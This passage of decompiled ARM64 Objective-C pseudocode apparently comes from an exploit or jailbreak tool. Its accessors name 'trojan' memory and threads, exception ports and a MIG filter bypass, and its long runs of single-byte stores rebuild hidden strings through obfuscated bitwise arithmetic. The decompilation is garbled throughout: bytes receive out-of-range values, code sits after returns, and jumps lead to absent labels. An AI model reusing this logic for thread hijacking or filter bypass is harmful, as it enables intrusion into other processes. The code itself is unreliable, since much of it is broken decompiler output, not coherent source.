    *(uint8_t *)(0x101fa09f0 + 0x2) = 0x6d;  /* 0x1013c8e00 */
    /* 0x1013c8e0c: bfxil w12, w11, #0, #6 */
    *(uint8_t *)(0x101fa09f0 + 0x3) = 0xaf;  /* 0x1013c8e10 */
    *(uint8_t *)(0x101fa09f0 + 0x4) = 0x74;  /* 0x1013c8e20 */
    *(uint8_t *)(0x101fa09f0 + 0x5) = 0x6d;  /* 0x1013c8e34 */
    *(uint8_t *)(0x101fa09f0 + 0x6) = 0xbf & (0x50 | ~ 0x13);  /* 0x1013c8e54 */
    *(uint8_t *)(0x101fa09f0 + 0x7) = 0x61;  /* 0x1013c8e60 */
    *(uint8_t *)(0x101fa09f0 + 0x8) = (0x3c & ~ 0x91) | 0x81 ^ 0xffffffc1;  /* 0x1013c8e7c */
    *(uint8_t *)(0x101fa09f0 + 0x9) = 0x6c;  /* 0x1013c8e90 */
    *(uint8_t *)(0x101fa09f0 + 0xa) = 0xffffff20;  /* 0x1013c8e9c */
    *(uint8_t *)(0x101fa09f0 + 0xb) = 0x69;  /* 0x1013c8eac */
    *(uint8_t *)(0x101fa09f0 + 0xc) = (0x71 | ~ 0xe0) & 0xee;  /* 0x1013c8ec8 */
    *(uint8_t *)(0x101fa09f0 + 0xd) = (0xf5 & ~ 0x9c) | 0x8;  /* 0x1013c8ee4 */
    *(uint8_t *)(0x101fa09f0 + 0xe) = 0x68;  /* 0x1013c8f00 */
    *(uint8_t *)(0x101fa09f0 + 0xf) = 0x20;  /* 0x1013c8f10 */
    *(uint8_t *)(0x101fa09f0 + 0x10) = 0x66;  /* 0x1013c8f20 */
    *(uint8_t *)(0x101fa09f0 + 0x11) = 0x61;  /* 0x1013c8f30 */
    *(uint8_t *)(0x101fa09f0 + 0x12) = 0x69;  /* 0x1013c8f3c */
    *(uint8_t *)(0x101fa09f0 + 0x13) = 0x6d;  /* 0x1013c8f54 */
    *(uint8_t *)(0x101fa09f0 + 0x14) = 0x65;  /* 0x1013c8f64 */
    *(uint8_t *)(0x101fa09f0 + 0x15) = 0x64;  /* 0x1013c8f80 */
    *(uint8_t *)(0x101fa09f0 + 0x16) = (0x36 & ~ 0x36) | 0x0;  /* 0x1013c8f90 */
    *(uint64_t *)(0x102083f2c) = 0x1;  /* 0x1013c8f98 */
    _objc_retain(initG7qV2nK9s);  /* 0x1013c8fac */
    *(uint64_t *)(frame + 0x0) = self;  /* 0x1013c8fb8 */
    *(uint64_t *)(frame + 0x8) = [Qv8Kp2ZmR5 class];  /* 0x1013c8fb8 */
    id r_8fc8 = [frame + 0x0 init:initG7qV2nK9s];  /* 0x1013c8fc8 */
    *(uint64_t *)(0x102083000 + 0xdb8) = 0;  /* 0x1013c8fd8 */
    _objc_release(*(uint64_t *)(0x102083000 + 0xdb8));  /* 0x1013c8fdc */
    id r_8ff0 = [r_8fc8 setLastError:0x0];  /* 0x1013c8ff0 */
    _objc_retainAutorelease(initG7qV2nK9s, @selector(setLastError:), 0x0);  /* 0x1013c8ff8 */
    id r_9004 = [0 UTF8String:0x0];  /* 0x1013c9004 */
    id r_901c = [r_8fc8 initJ8cV5qN2x:r_9004 useMigFilterBypass:useMigFilterBypass];  /* 0x1013c901c */
    *(uint64_t *)(frame + 0x64) = (r_901c == 0x0 ? 1 : 0);  /* 0x1013c9028 */
    if ((r_901c == 0x0 ) goto L_1013c9084;  /* 0x1013c9038 */
    goto L_1013c903c;  /* 0x1013c9038 */
    id r_9048 = [r_8fc8 lastError:r_9004];  /* 0x1013c9048 */
    uint64_t t_9050 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_9048);  /* 0x1013c9050 */
    _objc_storeStrong(0x102083db8, (t_9050 == 0x0 ? 0x101fa0a10 : t_9050));  /* 0x1013c9070 */
    _objc_release(t_9050);  /* 0x1013c9078 */
L_1013c907c:;
    goto L_1013c909c;  /* 0x1013c9080 */
L_1013c9084:;
    *(uint64_t *)(0x102083000 + 0xdb8) = 0;  /* 0x1013c9088 */
    _objc_release(*(uint64_t *)(0x102083000 + 0xdb8));  /* 0x1013c908c */
    _objc_retain(r_8fc8);  /* 0x1013c9094 */
L_1013c909c:;
    _objc_release(initG7qV2nK9s);  /* 0x1013c90a0 */
    _objc_release(r_8fc8);  /* 0x1013c90a8 */
    return r_8fc8;  /* 0x1013c90c4 */
    *(uint64_t *)(frame + 0x44) = ((t_9050 == 0x0 ? 0x101fa0a10 : t_9050) == 0x1 ? 1 : 0);  /* 0x1013c90d4 */
    if (((t_9050 == 0x0 ? 0x101fa0a10 : t_9050) == 0x1 ) goto L_1013c90e8;  /* 0x1013c90e4 */
    goto L_1013c9130;  /* 0x1013c90e4 */
    uint64_t t_90ec = (uint64_t)_objc_begin_catch(r_8fc8, (t_9050 == 0x0 ? 0x101fa0a10 : t_9050), r_9004);  /* 0x1013c90ec */
    uint64_t t_90f4 = (uint64_t)_objc_retainAutoreleasedReturnValue(t_90ec);  /* 0x1013c90f4 */
    [t_90f4 description:r_9004];  /* 0x1013c9104 */
    uint64_t t_910c = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013c910c */
    *(uint64_t *)(0x102083000 + 0xdb8) = t_910c;  /* 0x1013c9114 */
    _objc_release(*(uint64_t *)(0x102083000 + 0xdb8));  /* 0x1013c911c */
    _objc_release(t_90f4);  /* 0x1013c9124 */
    _objc_end_catch(0, @selector(description), r_9004);  /* 0x1013c9128 */
    goto L_1013c907c;  /* 0x1013c912c */
L_1013c9130:;
    goto L_1013c913c;  /* 0x1013c9130 */
L_1013c9134:;
    _objc_end_catch(0, @selector(description), r_9004);  /* 0x1013c9138 */
L_1013c913c:;
    __Unwind_Resume(0, @selector(description), r_9004);  /* 0x1013c9140 */
}

- (id)objectAtIndexedSubscript:(unsigned long long)objectAtIndexedSubscript
{
    uint8_t frame[0x20];
L_1013c9144:;
    _objc_alloc([Nt4Xc9LsH7 class], a1, objectAtIndexedSubscript);  /* 0x1013c9164 */
    [0 initH4mR8cP2v:self cT9nL4pX7d:objectAtIndexedSubscript];  /* 0x1013c9178 */
    if (((x30 ^ x30 >> 62) & 1) == 0) goto L_1013c9194;  /* 0x1013c918c */
L_1013c9190:;
    __builtin_trap();  /* brk ##0xc471 */  /* 0x1013c9190 */
L_1013c9194:;
    goto L_1018dad84;  /* 0x1013c9194 */
}

- (void)setTrojanMem:(unsigned long long)setTrojanMem
{
    uint8_t frame[0x20];
L_1013c9198:;
    self->_trojanMem = setTrojanMem;  /* 0x1013c9198 */
    return self;  /* 0x1013c919c */
}

- (id)lastError
{
    uint8_t frame[0x20];
L_1013c91a0:;
    return self->_lastError;  /* 0x1013c91a4 */
}

- (void)setLastError:(id)setLastError
{
    uint8_t frame[0x20];
L_1013c91a8:;
    goto L_1018daf14;  /* 0x1013c91b0 */
}

- (id)threadList
{
    uint8_t frame[0x20];
L_1013c91b4:;
    return self->_threadList;  /* 0x1013c91b8 */
}

- (void)setThreadList:(id)setThreadList
{
    uint8_t frame[0x20];
L_1013c91bc:;
    goto L_1018daf14;  /* 0x1013c91c4 */
}

- (BOOL)trojanMemIsStackFallback
{
    uint8_t frame[0x20];
L_1013c91c8:;
    return self->_trojanMemIsStackFallback;  /* 0x1013c91cc */
}

- (void)setTrojanMemIsStackFallback:(BOOL)setTrojanMemIsStackFallback
{
    uint8_t frame[0x20];
L_1013c91d0:;
    self->_trojanMemIsStackFallback = setTrojanMemIsStackFallback;  /* 0x1013c91d0 */
    return self;  /* 0x1013c91d4 */
}

- (unsigned long long)trojanMemScratchOffset
{
    uint8_t frame[0x20];
L_1013c91d8:;
    return self->_trojanMemScratchOffset;  /* 0x1013c91dc */
}

- (void)setTrojanMemScratchOffset:(unsigned long long)setTrojanMemScratchOffset
{
    uint8_t frame[0x20];
L_1013c91e0:;
    self->_trojanMemScratchOffset = setTrojanMemScratchOffset;  /* 0x1013c91e0 */
    return self;  /* 0x1013c91e4 */
}

- (int)pid
{
    uint8_t frame[0x20];
L_1013c91e8:;
    return self->_pid;  /* 0x1013c91ec */
}

- (void)setPid:(int)setPid
{
    uint8_t frame[0x20];
L_1013c91f0:;
    self->_pid = setPid;  /* 0x1013c91f0 */
    return self;  /* 0x1013c91f4 */
}

- (unsigned long long)callThreadAddr
{
    uint8_t frame[0x20];
L_1013c91f8:;
    return self->_callThreadAddr;  /* 0x1013c91fc */
}

- (void)setCallThreadAddr:(unsigned long long)setCallThreadAddr
{
    uint8_t frame[0x20];
L_1013c9200:;
    self->_callThreadAddr = setCallThreadAddr;  /* 0x1013c9200 */
    return self;  /* 0x1013c9204 */
}

- (unsigned long long)trojanThreadAddr
{
    uint8_t frame[0x20];
L_1013c9208:;
    return self->_trojanThreadAddr;  /* 0x1013c920c */
}

- (void)setTrojanThreadAddr:(unsigned long long)setTrojanThreadAddr
{
    uint8_t frame[0x20];
L_1013c9210:;
    self->_trojanThreadAddr = setTrojanThreadAddr;  /* 0x1013c9210 */
    return self;  /* 0x1013c9214 */
}

- (void).cxx_destruct
{
    uint8_t frame[0x20];
L_1013c9218:;
    _objc_storeStrong(self + 0xe58, 0x0);  /* 0x1013c9234 */
    if (((x30 ^ x30 >> 62) & 1) == 0) goto L_1013c9258;  /* 0x1013c9250 */
L_1013c9254:;
    __builtin_trap();  /* brk ##0xc471 */  /* 0x1013c9254 */
L_1013c9258:;
    goto L_1018daf14;  /* 0x1013c9258 */
}

- (BOOL)qT5mR8vD2n:(id)qT5mR8vD2n exceptionPort:(unsigned int)exceptionPort exception:(void *)exception thread:(unsigned long long)thread firstPortAddr:(unsigned long long)firstPortAddr
{
    uint8_t frame[0x300];
    uint64_t r_2708;
    uint64_t r_276c;
    uint64_t r_27a8;
    uint64_t r_27e4;
    uint64_t r_2820;
    uint64_t r_2854;
    uint64_t r_28f8;
    uint64_t r_29e8;
    uint64_t r_2a50;
    uint64_t r_2a98;
    uint64_t r_2adc;
    uint64_t t_23dc;
    uint64_t t_23f4;
    uint64_t t_2408;
    uint64_t t_2428;
    uint64_t t_2434;
    uint64_t t_2444;
    uint64_t t_2450;
    uint64_t t_2468;
    uint64_t t_2478;
    uint64_t t_2484;
    uint64_t t_249c;
    uint64_t t_24a8;
    uint64_t t_2550;
    uint64_t t_2558;
    uint64_t t_2564;
    uint64_t t_25e4;
    uint64_t t_25ec;
    uint64_t t_25f8;
    uint64_t t_2688;
    uint64_t t_2718;
    uint64_t t_272c;
    uint64_t t_2878;
    uint64_t t_28a0;
    uint64_t t_28d4;
    uint64_t t_2934;
    uint64_t t_294c;
    uint64_t t_2964;
    uint64_t t_2980;
    uint64_t t_298c;
    uint64_t t_2998;
    uint64_t t_29a4;
    uint64_t t_2a10;
    uint64_t t_2a1c;
    uint64_t t_2a28;
    uint64_t t_2a78;
    uint64_t t_2aa8;
    uint64_t t_2ab0;
    uint64_t t_2ac0;
    uint64_t v0_2948;
    uint64_t v0_2960;
    uint64_t v10_2974;
    uint64_t v8_2540;
    uint64_t v8_2868;
    uint64_t v8_2978;
    uint64_t v9_292c;
L_1013cc57c:;
    *(uint64_t *)(frame + 0x130) = firstPortAddr;  /* 0x1013cc5a4 */
    *(uint64_t *)(frame + 0x140) = thread;  /* 0x1013cc5a8 */
    *(uint64_t *)(frame + 0x138) = exceptionPort;  /* 0x1013cc5b0 */
    *(uint64_t *)(frame + 0x2a0) = 0x101fa5900;  /* 0x1013cc5c4 */
    *(uint64_t *)(frame + 0x29c) = ((*(uint32_t *)(0x102083f58)) == 0x0 ? 1 : 0);  /* 0x1013cc5dc */
    *(uint64_t *)(frame + 0x290) = 0x101fa2ae0;  /* 0x1013cc5f0 */
    *(uint64_t *)(frame + 0x28c) = 0x1e6;  /* 0x1013cc5f8 */
    *(uint64_t *)(frame + 0x280) = 0x101fa5910;  /* 0x1013cc604 */
    *(uint64_t *)(frame + 0x270) = 0x101fa5920;  /* 0x1013cc610 */
    *(uint64_t *)(frame + 0x260) = 0x101fa5930;  /* 0x1013cc61c */
    *(uint64_t *)(frame + 0x250) = 0x101fa2ae0;  /* 0x1013cc620 */
    *(uint64_t *)(frame + 0x24c) = 0x1ea;  /* 0x1013cc628 */
    *(uint64_t *)(frame + 0x240) = 0x101fa2ae0;  /* 0x1013cc62c */
    *(uint64_t *)(frame + 0x23c) = 0x1f8;  /* 0x1013cc634 */
    *(uint64_t *)(frame + 0x230) = 0x101fa5940;  /* 0x1013cc640 */
    *(uint64_t *)(frame + 0x220) = 0x101fa2ae0;  /* 0x1013cc644 */
    *(uint64_t *)(frame + 0x21c) = 0x1ed;  /* 0x1013cc64c */
    *(uint64_t *)(frame + 0x210) = 0x101fa5950;  /* 0x1013cc658 */
    *(uint64_t *)(frame + 0x200) = 0x101fa5960;  /* 0x1013cc664 */
    *(uint64_t *)(frame + 0x1f0) = 0x101fa5970;  /* 0x1013cc670 */
    *(uint64_t *)(frame + 0x1e0) = 0x101fa5980;  /* 0x1013cc67c */
    *(uint64_t *)(frame + 0x1d0) = 0x101fa2ae0;  /* 0x1013cc680 */
    *(uint64_t *)(frame + 0x1cc) = 0x1f2;  /* 0x1013cc688 */
    *(uint64_t *)(frame + 0x1c0) = 0x101fa5990;  /* 0x1013cc694 */
    *(uint64_t *)(frame + 0x1b0) = 0x101fa2ae0;  /* 0x1013cc698 */
    *(uint64_t *)(frame + 0x1ac) = 0x1f4;  /* 0x1013cc6a0 */
    *(uint64_t *)(frame + 0x1a0) = 0x101fa2ae0;  /* 0x1013cc6a4 */
    *(uint64_t *)(frame + 0x19c) = 0x1f6;  /* 0x1013cc6ac */
    *(uint64_t *)(frame + 0x190) = 0x101fa2ae0;  /* 0x1013cc6b0 */
    *(uint64_t *)(frame + 0x18c) = 0x1f6;  /* 0x1013cc6b4 */
    *(uint64_t *)(frame + 0x180) = 0x101fa2ae0;  /* 0x1013cc6b8 */
    *(uint64_t *)(frame + 0x17c) = 0x1f7;  /* 0x1013cc6c0 */
    *(uint64_t *)(frame + 0x170) = 0x101fa2ae0;  /* 0x1013cc6c4 */
    *(uint64_t *)(frame + 0x16c) = 0x1f8;  /* 0x1013cc6c8 */
    *(uint64_t *)(frame + 0x160) = 0x101fa2ae0;  /* 0x1013cc6cc */
    *(uint64_t *)(frame + 0x15c) = 0x1f9;  /* 0x1013cc6d4 */
    *(uint64_t *)(frame + 0x148) = exception;  /* 0x1013cc6d8 */
    *(uint64_t *)(frame + 0x150) = qT5mR8vD2n;  /* 0x1013cc6d8 */
    if (((*(uint32_t *)(0x102083f58)) == 0x0 ) goto L_1013cc6e4;  /* 0x1013cc6e0 */
    goto L_1013d238c;  /* 0x1013cc6e0 */
    *(uint8_t *)(0x101fa1470) = 0x25;  /* 0x1013cc704 */
    *(uint8_t *)(0x101fa1470 + 0x1) = 0xffffff73;  /* 0x1013cc710 */
    *(uint8_t *)(0x101fa1470 + 0x2) = 0x3a;  /* 0x1013cc720 */
    *(uint8_t *)(0x101fa1470 + 0x3) = (0xd0 & ~ 0xf0) | 0x20;  /* 0x1013cc73c */
    *(uint8_t *)(0x101fa1470 + 0x4) = 0xffffffffffffffff;  /* 0x1013cc750 */
    *(uint8_t *)(0x101fa1470 + 0x5) = 0x31;  /* 0x1013cc764 */
    *(uint8_t *)(0x101fa1470 + 0x6) = 0x7e;  /* 0x1013cc77c */
    *(uint8_t *)(0x101fa1470 + 0x7) = 0x3d;  /* 0x1013cc78c */
    *(uint8_t *)(0x101fa1470 + 0x8) = 0x30;  /* 0x1013cc7a0 */
    *(uint8_t *)(0x101fa1470 + 0x9) = (0xd7 & ~ 0xaf) | 0x28;  /* 0x1013cc7bc */
    *(uint8_t *)(0x101fa1470 + 0xa) = 0x25;  /* 0x1013cc7cc */
    *(uint8_t *)(0x101fa1470 + 0xb) = 0x6c;  /* 0x1013cc7e0 */
    *(uint8_t *)(0x101fa1470 + 0xc) = 0x6c;  /* 0x1013cc7f0 */
    *(uint8_t *)(0x101fa1470 + 0xd) = 0xc3;  /* 0x1013cc808 */
    *(uint8_t *)(0x101fa1470 + 0xe) = (0x46 & ~ 0x66) | 0x20;  /* 0x1013cc828 */
    *(uint8_t *)(0x101fa1470 + 0xf) = (0x2e | ~ 0xa9) & 0xf9;  /* 0x1013cc844 */
    *(uint8_t *)(0x101fa1470 + 0x10) = 0x31;  /* 0x1013cc850 */
    *(uint8_t *)(0x101fa1470 + 0x11) = 0x37;  /* 0x1013cc860 */
    *(uint8_t *)(0x101fa1470 + 0x12) = 0x3d;  /* 0x1013cc870 */
    *(uint8_t *)(0x101fa1470 + 0x13) = 0x30;  /* 0x1013cc87c */
    *(uint8_t *)(0x101fa1470 + 0x14) = 0x7b;  /* 0x1013cc894 */
    *(uint8_t *)(0x101fa1470 + 0x15) = 0x25;  /* 0x1013cc8a4 */
    *(uint8_t *)(0x101fa1470 + 0x16) = 0x1b;  /* 0x1013cc8c0 */
    *(uint8_t *)(0x101fa1470 + 0x17) = 0x6c;  /* 0x1013cc8d4 */
    *(uint8_t *)(0x101fa1470 + 0x18) = (0x18 & ~ 0x60) | 0x60;  /* 0x1013cc8ec */
    *(uint8_t *)(0x101fa1470 + 0x19) = 0x20;  /* 0x1013cc8f8 */
    *(uint8_t *)(0x101fa1470 + 0x1a) = 0x7d;  /* 0x1013cc910 */
    *(uint8_t *)(0x101fa1470 + 0x1b) = 0x31;  /* 0x1013cc920 */
    *(uint8_t *)(0x101fa1470 + 0x1c) = 0x38;  /* 0x1013cc934 */
    *(uint8_t *)(0x101fa1470 + 0x1d) = 0x3d;  /* 0x1013cc944 */
    /* 0x1013cc954: bfxil w8, w9, #0, #6 */
    *(uint8_t *)(0x101fa1470 + 0x1e) = 0xc0;  /* 0x1013cc95c */
    *(uint8_t *)(0x101fa1470 + 0x1f) = 0x78;  /* 0x1013cc96c */
    /* 0x1013cc97c: bfxil w9, w8, #0, #2 */
    *(uint8_t *)(0x101fa1470 + 0x20) = (0xfc & ~ 0x0) ^ 0xd9;  /* 0x1013cc988 */
    *(uint8_t *)(0x101fa1470 + 0x21) = 0x6c;  /* 0x1013cc998 */
    *(uint8_t *)(0x101fa1470 + 0x22) = 0x6c;  /* 0x1013cc9a8 */
    *(uint8_t *)(0x101fa1470 + 0x23) = 0x78;  /* 0x1013cc9b8 */
    *(uint8_t *)(0x101fa1470 + 0x24) = 0x20;  /* 0x1013cc9c8 */
    *(uint8_t *)(0x101fa1470 + 0x25) = 0x7c;  /* 0x1013cc9e0 */
    *(uint8_t *)(0x101fa1470 + 0x26) = 0x31;  /* 0x1013cc9f0 */
    *(uint8_t *)(0x101fa1470 + 0x27) = 0x39;  /* 0x1013cca00 */
    *(uint8_t *)(0x101fa1470 + 0x28) = (0xa7 & ~ 0x7a) | 0x58 ^ 0xe0;  /* 0x1013cca24 */
    *(uint8_t *)(0x101fa1470 + 0x29) = (0xb0 & ~ 0x33) | 0x3 ^ 0xb3;  /* 0x1013cca4c */
    *(uint8_t *)(0x101fa1470 + 0x2a) = 0x78;  /* 0x1013cca5c */
    *(uint8_t *)(0x101fa1470 + 0x2b) = 0x99999925;  /* 0x1013cca68 */
    *(uint8_t *)(0x101fa1470 + 0x2c) = 0x81 | (0x7e & ~ 0xed);  /* 0x1013cca84 */
    *(uint8_t *)(0x101fa1470 + 0x2d) = 0xd3;  /* 0x1013ccaa4 */
    *(uint8_t *)(0x101fa1470 + 0x2e) = 0x78;  /* 0x1013ccab4 */
    *(uint8_t *)(0x101fa1470 + 0x2f) = 0x52 | (0xad & ~ 0x72);  /* 0x1013ccad8 */
    *(uint8_t *)(0x101fa1470 + 0x30) = 0xfffffffffffffffd;  /* 0x1013ccaec */
    *(uint8_t *)(0x101fa1470 + 0x31) = 0x3b;  /* 0x1013ccb04 */
    *(uint8_t *)(0x101fa1470 + 0x32) = (0x8d | ~ 0x42) & 0x72;  /* 0x1013ccb28 */
    *(uint8_t *)(0x101fa1470 + 0x33) = (0x52 & ~ 0x1e) | 0xc ^ 0x71;  /* 0x1013ccb48 */
    *(uint8_t *)(0x101fa1470 + 0x34) = 0x30;  /* 0x1013ccb54 */
    *(uint8_t *)(0x101fa1470 + 0x35) = 0x78;  /* 0x1013ccb64 */
    *(uint8_t *)(0x101fa1470 + 0x36) = (0x5 & ~ 0x20) | 0x20;  /* 0x1013ccb80 */
    *(uint8_t *)(0x101fa1470 + 0x37) = 0xa3;  /* 0x1013ccb98 */
    *(uint8_t *)(0x101fa1470 + 0x38) = 0x6c;  /* 0x1013ccbac */
    *(uint8_t *)(0x101fa1470 + 0x39) = 0xffffff78;  /* 0x1013ccbb8 */
    *(uint8_t *)(0x101fa1470 + 0x3a) = 0x23;  /* 0x1013ccbcc */
    *(uint8_t *)(0x101fa1470 + 0x3b) = 0x84 | (0xb & ~ 0x8c);  /* 0x1013ccbf0 */
    *(uint8_t *)(0x101fa1470 + 0x3c) = 0x32;  /* 0x1013ccc00 */
    *(uint8_t *)(0x101fa1470 + 0x3d) = 0xde;  /* 0x1013ccc18 */
    *(uint8_t *)(0x101fa1470 + 0x3e) = 0x3d;  /* 0x1013ccc2c */
    *(uint8_t *)(0x101fa1470 + 0x3f) = 0x30;  /* 0x1013ccc3c */
    *(uint8_t *)(0x101fa1470 + 0x40) = 0x78;  /* 0x1013ccc48 */
    *(uint8_t *)(0x101fa1470 + 0x41) = 0x25;  /* 0x1013ccc54 */
    *(uint8_t *)(0x101fa1470 + 0x42) = 0x7f;  /* 0x1013ccc68 */
    *(uint8_t *)(0x101fa1470 + 0x43) = 0x6c;  /* 0x1013ccc7c */
    *(uint8_t *)(0x101fa1470 + 0x44) = (0xc5 & ~ 0xbd) | 0x38;  /* 0x1013ccc98 */
    *(uint8_t *)(0x101fa1470 + 0x45) = 0x20;  /* 0x1013ccca4 */
    *(uint8_t *)(0x101fa1470 + 0x46) = 0x78;  /* 0x1013cccb0 */
    *(uint8_t *)(0x101fa1470 + 0x47) = 0x32;  /* 0x1013cccc0 */
    *(uint8_t *)(0x101fa1470 + 0x48) = 0x76;  /* 0x1013cccd4 */
    *(uint8_t *)(0x101fa1470 + 0x49) = (0x21 & ~ 0x54) | 0x54 ^ 0x48;  /* 0x1013cccf8 */
    *(uint8_t *)(0x101fa1470 + 0x4a) = (0xca | ~ 0x5) & 0x35;  /* 0x1013ccd10 */
    *(uint8_t *)(0x101fa1470 + 0x4b) = 0x78;  /* 0x1013ccd1c */
    *(uint8_t *)(0x101fa1470 + 0x4c) = (0x73 & ~ 0xe7) | 0x84 ^ 0xb1;  /* 0x1013ccd40 */
    *(uint8_t *)(0x101fa1470 + 0x4d) = 0x6c;  /* 0x1013ccd4c */
    *(uint8_t *)(0x101fa1470 + 0x4e) = 0x7777776c;  /* 0x1013ccd58 */
    *(uint8_t *)(0x101fa1470 + 0x4f) = 0x78;  /* 0x1013ccd64 */
    *(uint8_t *)(0x101fa1470 + 0x50) = (0xe8 & ~ 0xc8) | 0x0;  /* 0x1013ccd80 */
    *(uint8_t *)(0x101fa1470 + 0x51) = 0x78;  /* 0x1013ccd90 */
    *(uint8_t *)(0x101fa1470 + 0x52) = 0x7f;  /* 0x1013ccda8 */
    *(uint8_t *)(0x101fa1470 + 0x53) = 0xffffff33;  /* 0x1013ccdb4 */
    *(uint8_t *)(0x101fa1470 + 0x54) = 0x7d;  /* 0x1013ccdcc */
    *(uint8_t *)(0x101fa1470 + 0x55) = 0x30;  /* 0x1013ccde0 */
    *(uint8_t *)(0x101fa1470 + 0x56) = 0x78;  /* 0x1013ccdf0 */
    *(uint8_t *)(0x101fa1470 + 0x57) = (0x3e & ~ 0x62) | 0x40 ^ 0x79;  /* 0x1013cce10 */
    *(uint8_t *)(0x101fa1470 + 0x58) = (0x5d & ~ 0x31) | 0x20;  /* 0x1013cce30 */
    *(uint8_t *)(0x101fa1470 + 0x59) = 0x6c;  /* 0x1013cce40 */
    *(uint8_t *)(0x101fa1470 + 0x5a) = 0x78;  /* 0x1013cce54 */
    *(uint8_t *)(0x101fa1470 + 0x5b) = 0x6c;  /* 0x1013cce6c */
    *(uint8_t *)(0x101fa1470 + 0x5c) = 0xef;  /* 0x1013cce84 */
    *(uint8_t *)(0x101fa13b0) = 0xdddddd25;  /* 0x1013ccea0 */
    *(uint8_t *)(0x101fa13b0 + 0x1) = (0xa8 | ~ 0x24) & 0x77;  /* 0x1013ccebc */
    *(uint8_t *)(0x101fa13b0 + 0x2) = 0x3a;  /* 0x1013ccec8 */
    *(uint8_t *)(0x101fa13b0 + 0x3) = 0x20;  /* 0x1013cced4 */
    *(uint8_t *)(0x101fa13b0 + 0x4) = 0xffffff78;  /* 0x1013ccee0 */
    *(uint8_t *)(0x101fa13b0 + 0x5) = 0x3d;  /* 0x1013ccef4 */
    *(uint8_t *)(0x101fa13b0 + 0x6) = 0x3d;  /* 0x1013ccf04 */
    *(uint8_t *)(0x101fa13b0 + 0x7) = 0x30;  /* 0x1013ccf14 */
    *(uint8_t *)(0x101fa13b0 + 0x8) = 0x78;  /* 0x1013ccf20 */
    *(uint8_t *)(0x101fa13b0 + 0x9) = 0x8f;  /* 0x1013ccf3c */
    *(uint8_t *)(0x101fa13b0 + 0xa) = 0x6c;  /* 0x1013ccf48 */
    *(uint8_t *)(0x101fa13b0 + 0xb) = 0x6c;  /* 0x1013ccf5c */
    *(uint8_t *)(0x101fa13b0 + 0xc) = (0xf5 & ~ 0x8d) | 0x8;  /* 0x1013ccf78 */
    *(uint8_t *)(0x101fa13b0 + 0xd) = (0x9c & ~ 0xbc) | 0x20;  /* 0x1013ccf9c */
    *(uint8_t *)(0x101fa13b0 + 0xe) = 0x7e;  /* 0x1013ccfb8 */
    *(uint8_t *)(0x101fa13b0 + 0xf) = 0xf7 & (0x48 | ~ 0x71);  /* 0x1013ccfd4 */
    *(uint8_t *)(0x101fa13b0 + 0x10) = 0x3d;  /* 0x1013ccfe4 */
    *(uint8_t *)(0x101fa13b0 + 0x11) = 0x32;  /* 0x1013ccff8 */
    *(uint8_t *)(0x101fa13b0 + 0x12) = 0x99;  /* 0x1013cd01c */
    *(uint8_t *)(0x101fa13b0 + 0x13) = 0x25;  /* 0x1013cd028 */
    *(uint8_t *)(0x101fa13b0 + 0x14) = 0x6c;  /* 0x1013cd034 */
    *(uint8_t *)(0x101fa13b0 + 0x15) = 0x7c;  /* 0x1013cd050 */
    *(uint8_t *)(0x101fa13b0 + 0x16) = 0x78;  /* 0x1013cd060 */
    *(uint8_t *)(0x101fa13b0 + 0x17) = 0x20;  /* 0x1013cd06c */
    *(uint8_t *)(0x101fa13b0 + 0x18) = 0x1 | (0xd6 & ~ 0x51);  /* 0x1013cd090 */
    *(uint8_t *)(0x101fa13b0 + 0x19) = 0x4 | (0xdb & ~ 0x15);  /* 0x1013cd0b0 */
    *(uint8_t *)(0x101fa13b0 + 0x1a) = 0xef & (0x12 | ~ 0x22);  /* 0x1013cd0d4 */
    *(uint8_t *)(0x101fa13b0 + 0x1b) = (0x9e & ~ 0xa3) | 0x21;  /* 0x1013cd0ec */
    *(uint8_t *)(0x101fa13b0 + 0x1c) = 0x30;  /* 0x1013cd0f8 */
    *(uint8_t *)(0x101fa13b0 + 0x1d) = 0x78;  /* 0x1013cd10c */
    *(uint8_t *)(0x101fa13b0 + 0x1e) = 0x48 | (0x96 & ~ 0x4c);  /* 0x1013cd12c */
    *(uint8_t *)(0x101fa13b0 + 0x1f) = 0x6c;  /* 0x1013cd138 */
    *(uint8_t *)(0x101fa13b0 + 0x20) = (0x92 & ~ 0xf3) | 0x61 ^ 0xd;  /* 0x1013cd160 */
    *(uint8_t *)(0x101fa13b0 + 0x21) = 0xfffffffffffffffc;  /* 0x1013cd174 */
    *(uint8_t *)(0x101fa13b0 + 0x22) = 0x20;  /* 0x1013cd180 */
    /* 0x1013cd190: bfxil w10, w11, #0, #5 */
    *(uint8_t *)(0x101fa13b0 + 0x23) = 0x80;  /* 0x1013cd198 */
    *(uint8_t *)(0x101fa13b0 + 0x24) = 0x31;  /* 0x1013cd1a8 */
    *(uint8_t *)(0x101fa13b0 + 0x25) = 0x31;  /* 0x1013cd1b8 */
    *(uint8_t *)(0x101fa13b0 + 0x26) = (0x2e | ~ 0xec) & 0xfd;  /* 0x1013cd1d4 */
    *(uint8_t *)(0x101fa13b0 + 0x27) = 0x30;  /* 0x1013cd1e0 */
    *(uint8_t *)(0x101fa13b0 + 0x28) = 0x7c;  /* 0x1013cd1f4 */
    *(uint8_t *)(0x101fa13b0 + 0x29) = 0x2f;  /* 0x1013cd208 */
    *(uint8_t *)(0x101fa13b0 + 0x2a) = 0x81 | (0x72 & ~ 0xe1);  /* 0x1013cd220 */
    *(uint8_t *)(0x101fa13b0 + 0x2b) = 0x11 | (0x8a & ~ 0x19);  /* 0x1013cd240 */
    *(uint8_t *)(0x101fa13b0 + 0x2c) = 0x78;  /* 0x1013cd250 */
    *(uint8_t *)(0x101fa13b0 + 0x2d) = (0xe6 & ~ 0x4d) | 0x9 ^ 0x8b;  /* 0x1013cd270 */
    *(uint8_t *)(0x101fa13b0 + 0x2e) = 0xffffff78;  /* 0x1013cd27c */
    *(uint8_t *)(0x101fa13b0 + 0x2f) = (0x5d & ~ 0x4c) | 0x0 ^ 0x20;  /* 0x1013cd298 */
    *(uint8_t *)(0x101fa13b0 + 0x30) = 0x32;  /* 0x1013cd2a8 */
    *(uint8_t *)(0x101fa13b0 + 0x31) = 0x3d;  /* 0x1013cd2c0 */
    *(uint8_t *)(0x101fa13b0 + 0x32) = 0x34;  /* 0x1013cd2d4 */
    *(uint8_t *)(0x101fa13b0 + 0x33) = (0x10 & ~ 0xc2) | 0xc2 ^ 0xaaaaaaaa;  /* 0x1013cd2f0 */
    *(uint8_t *)(0x101fa13b0 + 0x34) = (0x7c & ~ 0x59) | 0x1;  /* 0x1013cd308 */
